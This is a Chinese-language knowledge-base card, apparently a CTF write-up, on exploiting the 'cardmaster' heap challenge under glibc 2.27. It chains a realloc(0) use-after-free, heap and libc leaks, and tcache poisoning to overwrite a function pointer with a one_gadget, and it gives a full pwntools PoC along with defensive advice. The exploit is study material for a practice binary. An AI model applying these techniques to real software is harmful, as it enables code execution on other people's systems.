---
id: binary-pwn-heap-cardmaster-heap-leak-func-pointer-onegadget
title: cardmaster 的另一条利用路线：realloc(card_len=0) UAF 泄露堆地址，按固定偏移定位 manager->func 并用 tcache 投毒改写成 one_gadget，菜单 get 触发
type: scenario
domain: binary
path: binary/pwn/heap
technique: cardmaster-realloc-uaf-heap-leak-manager-func-onegadget
tags:
- pwn
- heap
- realloc
- uaf
- tcache
- function-pointer
- one-gadget
- heap-leak
- glibc-2.27
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1111
  verified_at: '2026-12-13T03:26:03+08:00'
  notes: 已对照原文全文核对（本文无图片）：srand(0xDEADBEEF)、manager结构0x28字节与init_card各字段、set中card==data时malloc(4*card_len)否则realloc、card_len=0时realloc(card,0)返回NULL而if(card_address)条件回写使card保留悬空指针、heap_manager直接赋值realloc(...,8*card_len)在0时被置NULL、get经card_manager->func间接调用并以%s打印card、两次set(0,0,0,0)造成0x410 card块tcache自环与0x800 heap_manager块进unsorted、get泄露堆地址、init后set(0,0,0,0)取unsorted残留泄main_arena减0x3ebca0、func=heap+0x37c8、one_gadget one[6]=0x10a38c、exp中addr=heap-0x3d0与set_content(0x8,1,1,p64(addr+0x100))布置均与卡一致。与既有同题卡binary-pwn-heap-realloc-size0-free-tcache-dup-freehook为同题不同利用路线（本卡泄堆地址+改manager->func函数指针调one_gadget，既有卡__free_hook=system），dedup判并列成立，两卡互补。原文未给CVE/版本区间，glibc 2.27为题目环境未填affected_versions；无sources字段；标题/别名/正文无比赛名。未验证点：本地未复跑exp。
url: /docs/binary/pwn/heap/binary-pwn-heap-cardmaster-heap-leak-func-pointer-onegadget/
draft: false
kb_aliases:
- cardmaster
- CARD MASTER
- realloc 0 UAF
- manager->func 函数指针劫持
- 堆地址泄露 相对偏移
- one_gadget 替换 func
- show/get 泄露堆指针
---

## 一句话结论

cardmaster 堆题在 `card_len=0` 时 `realloc(card, 0)` 已释放 `card` 却因 `if (card_address) card=card_address;` 保留悬空指针，`get` 功能又按 `%s` 打印该指针内容——先让卡牌堆块里填满堆指针，free 后用 `get` 读出堆地址；再让 `card` 从 unsorted bin 取出泄露 libc；然后用同样的 UAF + tcache 投毒把分配引到 `manager->func`（相对 `heap_address` 的固定偏移，调试取得如 +0x37c8），写入 one_gadget，最后选菜单 `get` 调用 `(card_manager->func)(card_manager)` 直接 getshell——完全绕开 `__free_hook`。

## 原理

- **管理结构**：`manager { card_len; heap_size; random_level; card*; func*; heap_manager* }`（0x28 字节），`init_card` 初始化 `card` 指向 data 段花色串 `♥♠♦♣`、`func` 指向 `output_func`、`heap_manager` 指向保存各花色堆块地址的数组。
- **漏洞点**：`set` 读入 `card_len/heap_size/random_level`；当 `card` 仍为初始 data 地址时 `malloc(4*card_len)`，否则 `realloc(card, 4*card_len)`；`heap_manager = realloc(heap_manager, 8*card_len)`；随后按 `card_len × heap_size` 创建堆块并写花色/位置。`card_len=0` 时 `realloc(card, 0)` 等价 free 且返回 NULL，而 `if (card_address) { card = card_address; read(...) }` 使 `manager->card` 保留悬空指针，形成 UAF（`heap_manager` 的 8*0 realloc 同样释放）。
- **泄堆地址**：`set(0xff, 1, 0, 'a'*0xff)` 创建 0x3fc 的 `card` 块与 0xff 个 0x20 堆块，堆块内容含堆地址；两次 `set(0,0,0,0)` 把 `card` 释放进 tcache、`heap_manager` 释放进 unsorted bin；`get`（3 号菜单）用 `printf("suit chara set:%s", manager->card)` 打印悬空块内容，读出的前 6 字节即堆地址。
- **泄 libc**：`init` 后 `set(0,0,0,0)` 让 `card` 块从 unsorted bin 取出，块首残留 `main_arena` 指针；`get` 读出后减 0x3ebca0 得 libc 基址。
- **改 func**：调试确定 `manager->func` 相对泄露的 `heap_address` 的偏移（本例 `heap_address + 0x37c8`）；用 `card_len=0x40` 的 `set` 分配/释放 `4*0x40=0x100` 的 `card` 块两次造成 tcache 自环，再 `set` 写入 `p64(func)` 改写 fd，使后续同尺寸分配返回 `manager->func` 地址；写入 one_gadget（如 libc+0x10a38c）后选 `get`，`(manager->func)(manager)` 直接执行 one_gadget。
- **为何选 func 而非 hook**：该路线只需堆地址与相对偏移，不依赖 `__free_hook` 调用时机，在无 free 触发点或高版本无 hook 的环境同样可行；代价是多一次堆地址泄露与偏移调试。

## 触发条件

- 目标为 glibc 2.27（tcache 无 double free 检查），程序用 `realloc(ptr, 4*card_len)` 且 `card_len` 可为 0，回写指针前有 `if (ret)` 保护，`get` 功能以 `%s` 打印 `card` 且通过 `manager->func` 间接调用。
- `card` 与 `func` 位于同一堆区域，二者相对偏移在目标二进制中固定（无 PIE 或已泄堆地址后可加偏移）。

## 利用步骤

1. `set(0xff,1,0,'a'*0xff)` 让卡牌堆区充满堆指针；两次 `set(0,0,0,0)` 用 realloc(size=0) 释放 `card`/`heap_manager`。
2. `get` 读 `%s` 泄露悬空 `card` 块内容 → `heap_address`；按需修正（本例 exp 用 `heap_address-0x3d0` 再在偏移处写指针布置）。
3. `init` 后 `set(0,0,0,0)` 使 `card` 从 unsorted bin 取回，`get` 读出 `main_arena` → libc 基址（-0x3ebca0）。
4. 调试取 `manager->func` 相对偏移（`heap_address+0x37c8`）。
5. tcache 自环布置：多次 `init` 后用 `set(0x40,0,0,'a'*0xff)` 与 `set(0,0,0,0)` 反复释放 0x100 块，`set(0x40,0,0,p64(func))` 改 fd。
6. `set(0x40,0,0,p64(one_gadget))` 使分配返回 `func` 并写入；`get` 触发函数指针调用 getshell。

## PoC

```python
from pwn import *
p = process('./pwn')          # 远程则 remote(host, port)

def init(): p.sendlineafter(b'>>', b'1')
def setc(n, rng, lvl, data):
    p.sendlineafter(b'>>', b'2')
    p.sendlineafter(b'count', str(n)); p.sendlineafter(b'range', str(rng))
    p.sendlineafter(b'level', str(lvl))
    if data: p.sendafter(b'set', data)
def get(): p.sendlineafter(b'>>', b'3')

setc(0xff, 1, 0, b'a'*0xff)     # 堆块填堆指针
setc(0, 0, 0, None)             # realloc(card,0)=free，指针残留
setc(0, 0, 0, None)
get(); p.recvuntil(b'set:')
heap = u64(p.recv(6)[-6:].ljust(8, b'\x00'))   # 泄露堆地址
setc(0x8, 1, 1, p64(heap - 0x3d0 + 0x100))     # 按 exp 布置
init(); setc(0, 0, 0, None)
get(); libc = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x3ebca0
func = heap + 0x37c8                            # 调试所得相对偏移
init(); init(); init()
setc(0x40, 0, 0, b'a'*0xff)
setc(0, 0, 0, None)
setc(0x40, 0, 0, p64(func))                     # 改 tcache fd -> func
init(); setc(0x40, 0, 0, b'a'*0xff); setc(0x40, 0, 0, b'a'*0xff)
init(); setc(0x40, 0, 0, p64(libc + 0x10a38c))  # one_gadget 写入 func
get()                                           # (manager->func)(manager)
p.interactive()
```

偏移/one_gadget 下标按目标 libc 与二进制调整；exp 中的 tcache 自环节奏可精简，关键是两次释放同尺寸块后改写 fd。

## 变体与关联

- 同题另一条路线是 `__free_hook=system`（见 [[binary-pwn-heap-realloc-size0-free-tcache-dup-freehook]]）：无需堆地址泄露，但依赖 free 触发与 libc hook；本卡为函数指针变体，互补。
- 通用“函数指针表 + tcache 投毒”可参考 [[ctf-pwn-double-free-funcptr-table-freehook]]。
- `realloc(ptr,0)` 的边界语义与其它 realloc 边界利用见 [[binary-pwn-heap-realloc-size0-free-tcache-dup-freehook]]、[[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]。

## 检测与防御

- 代码层：`realloc` 结果必须无条件判空回写或显式 `free+NULL`；管理结构中的函数指针与数据指针分离存放（如只读函数表），避免同堆区相对偏移可算。
- 分配器：升级 glibc（tcache 双释放检查/key）、启用 ASLR；CTF 外监控 `realloc(…,0)` 后继续使用旧指针的模式。
- 运行：菜单间接调用函数指针前校验其是否仍在合法函数表范围内。

## 备注

原文为同一 cardmaster 题的独立题解，明确说明 exp 可打通；文中未给出 CVE/版本区间，glibc 2.27 为题目环境。标题/正文未使用比赛名称。
